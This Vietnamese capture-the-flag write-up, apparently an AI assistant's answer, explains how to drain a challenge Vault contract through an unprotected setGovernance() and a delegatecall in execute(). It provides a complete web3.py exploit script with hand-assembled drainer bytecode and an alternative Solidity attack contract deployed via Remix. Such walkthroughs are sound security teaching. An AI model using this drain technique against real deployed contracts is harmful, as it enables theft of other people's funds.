

Chào bạn, đây là một bài CTF Smart Contract khá thú vị. Tác giả đã cố tình giăng một cái bẫy (Rabbit hole) để đánh lạc hướng bạn. 

Dưới đây là phân tích chi tiết lỗ hổng và cách để bạn lấy được Flag.

### 1. Phân tích lỗ hổng
Mục tiêu của đề bài là "drain the VAULT" (rút cạn tiền trong contract) để hàm `isSolved()` trả về `true`.

Nếu nhìn vào hàm `withdraw()`, bạn sẽ thấy có 2 điều kiện rất gắt gao:
```solidity
require(!paused, "paused");
require(msg.sender == admin, "not admin");
```
Tác giả cố tình đưa thêm contract `Governance` và lời gợi ý *"now we can add proposals too"* để dụ bạn dùng hàm `setProposal` ghi đè lên biến `paused` (nằm ở Slot 0 trong storage). Tuy nhiên, kể cả khi bạn unpause được contract, bạn vẫn **không bao giờ vượt qua được điều kiện `msg.sender == admin`** vì biến `admin` nằm ở Slot 1 và hoàn toàn không có hàm nào can thiệp được vào Slot 1.

**Vậy lỗ hổng thực sự nằm ở đâu?**
Hãy nhìn vào hàm `setGovernance` và `execute`:
```solidity
function setGovernance(address _g) public {
    governance = _g; // <--- KHÔNG KIỂM TRA QUYỀN ADMIN !!!
}

function execute(bytes calldata data) public {
    (bool ok,) = governance.delegatecall(data);
    require(ok);
}
```
- Hàm `setGovernance` là `public` và không có bất kỳ modifier nào bảo vệ. Ai cũng có thể tự do thay đổi địa chỉ của `governance`.
- Hàm `execute` sử dụng `delegatecall` gọi tới địa chỉ `governance` đó. Trong Solidity, `delegatecall` cho phép **chạy code của contract mục tiêu, nhưng lại sử dụng tiền và dữ liệu của contract hiện tại**.

👉 **Hướng tấn công:** Bạn chỉ cần tự viết một contract độc hại (Malicious Contract) có lệnh rút tiền, gắn địa chỉ của nó vào bằng `setGovernance()`, sau đó gọi `execute()`. Khi đó Vault sẽ ngoan ngoãn tự chạy code rút cạn tiền và gửi cho bạn.

---

### 2. Cách giải (Dùng Web3.py)
Vì bạn đang sử dụng Python và thư viện `web3.py`, tôi đã viết sẵn một script giải quyết tự động hoàn toàn bài này. 

Để tối ưu, thay vì bạn phải tự compile bằng thư viện phức tạp, tôi đã dịch sẵn cho bạn một đoạn **Bytecode hợp ngữ siêu ngắn (chỉ 14 bytes)**. Khi deploy đoạn bytecode này, nó sẽ tạo ra một contract với chức năng duy nhất: **Bơm thẳng toàn bộ số dư của nó về ví của người vừa gọi.**

Bạn hãy tạo file `solve.py` và chạy script sau (Nhớ cập nhật đúng thông tin lấy được từ `nc`):

```python
from web3 import Web3

# 1. THAY THẾ CÁC THÔNG TIN DƯỚI ĐÂY BẰNG THÔNG TIN TỪ NETCAT
RPC_URL = "http://135.235.193.111:1337/..." # Điền URL RPC
PRIVATE_KEY = "0x..." # Điền Private key của bạn
VAULT_ADDRESS = "0x..." # Điền địa chỉ contract Vault

# Kết nối tới mạng
w3 = Web3(Web3.HTTPProvider(RPC_URL))
account = w3.eth.account.from_key(PRIVATE_KEY)
player = account.address
print(f"[*] Ví người chơi: {player}")

def send_tx(tx_dict):
    tx_dict['nonce'] = w3.eth.get_transaction_count(player)
    tx_dict['gasPrice'] = w3.eth.gas_price
    if 'gas' not in tx_dict:
        tx_dict['gas'] = 3000000
    
    signed_tx = w3.eth.account.sign_transaction(tx_dict, PRIVATE_KEY)
    tx_hash = w3.eth.send_raw_transaction(signed_tx.rawTransaction)
    print(f"[*] Đang xử lý giao dịch: {tx_hash.hex()} ...")
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    return receipt

# 2. Deploy Contract Tấn công
print("\n[*] Bước 1: Deploying Malicious Contract...")
# Bytecode này thực thi: payable(msg.sender).call{value: address(this).balance}("");
malicious_bytecode = "0x600e80600b6000396000f360006000600060003031335af100"

tx_deploy = {
    'to': None, # Deploy contract thì trường 'to' để trống
    'data': malicious_bytecode,
    'chainId': w3.eth.chain_id
}
receipt = send_tx(tx_deploy)
attack_address = receipt.contractAddress
print(f"[+] Malicious contract đã được deploy tại: {attack_address}")

# 3. Khởi tạo đối tượng tương tác với Vault
vault_abi = [
    {"inputs":[{"internalType":"address","name":"_g","type":"address"}],"name":"setGovernance","outputs":[],"stateMutability":"nonpayable","type":"function"},
    {"inputs":[{"internalType":"bytes","name":"data","type":"bytes"}],"name":"execute","outputs":[],"stateMutability":"nonpayable","type":"function"},
    {"inputs":[],"name":"isSolved","outputs":[{"internalType":"bool","name":"","type":"bool"}],"stateMutability":"view","type":"function"}
]
vault = w3.eth.contract(address=VAULT_ADDRESS, abi=vault_abi)

# 4. Chiếm quyền Governance
print("\n[*] Bước 2: Gọi setGovernance() đổi mục tiêu...")
tx_set_gov = vault.functions.setGovernance(attack_address).build_transaction({
    'chainId': w3.eth.chain_id
})
send_tx(tx_set_gov)

# 5. Rút tiền
print("\n[*] Bước 3: Gọi execute() kích hoạt delegatecall để drain Vault...")
tx_execute = vault.functions.execute(b"").build_transaction({
    'chainId': w3.eth.chain_id
})
send_tx(tx_execute)

# 6. Kiểm tra lại kết quả
is_solved = vault.functions.isSolved().call()
if is_solved:
    print("\n[+] Xong! Vault đã bị vét sạch (isSolved = True). Hãy quay lại terminal nc để lấy FLAG!")
else:
    print("\n[-] Có lỗi xảy ra, kiểm tra lại.")
```

---

### Alternative: Cách giải bằng Remix IDE + Metamask (Nếu lười chạy code)
Nếu bạn không muốn setup python, bạn hoàn toàn có thể giải bằng trình duyệt theo các bước:
1. Thêm mạng RPC từ `nc` vào Metamask và import khóa Private Key.
2. Truy cập [Remix IDE](https://remix.ethereum.org/). Tạo 1 file mới `Attack.sol` chứa code sau:
```solidity
pragma solidity ^0.8.20;
contract Attack {
    fallback() external {
        payable(msg.sender).transfer(address(this).balance);
    }
}
```
3. Compile contract `Attack`. Sau đó vào mục *Deploy & Run Transactions*, chọn môi trường là **Injected Provider - MetaMask** và nhấn **Deploy**.
4. Copy **địa chỉ của contract `Attack`** bạn vừa tạo.
5. Quay lại Remix, ở ô `At Address` bạn dán **địa chỉ của contract Vault** vào để load giao diện tương tác với đề bài.
6. Mở Vault ra:
    - Chạy hàm `setGovernance` với tham số là địa chỉ `Attack` bạn lấy được ở Bước 4.
    - Chạy hàm `execute` với tham số là `0x00` (dữ liệu rác để kích hoạt fallback).
7. Vault bị cạn tiền, quay trở lại terminal của CTF để lấy Flag. Chúc bạn thành công!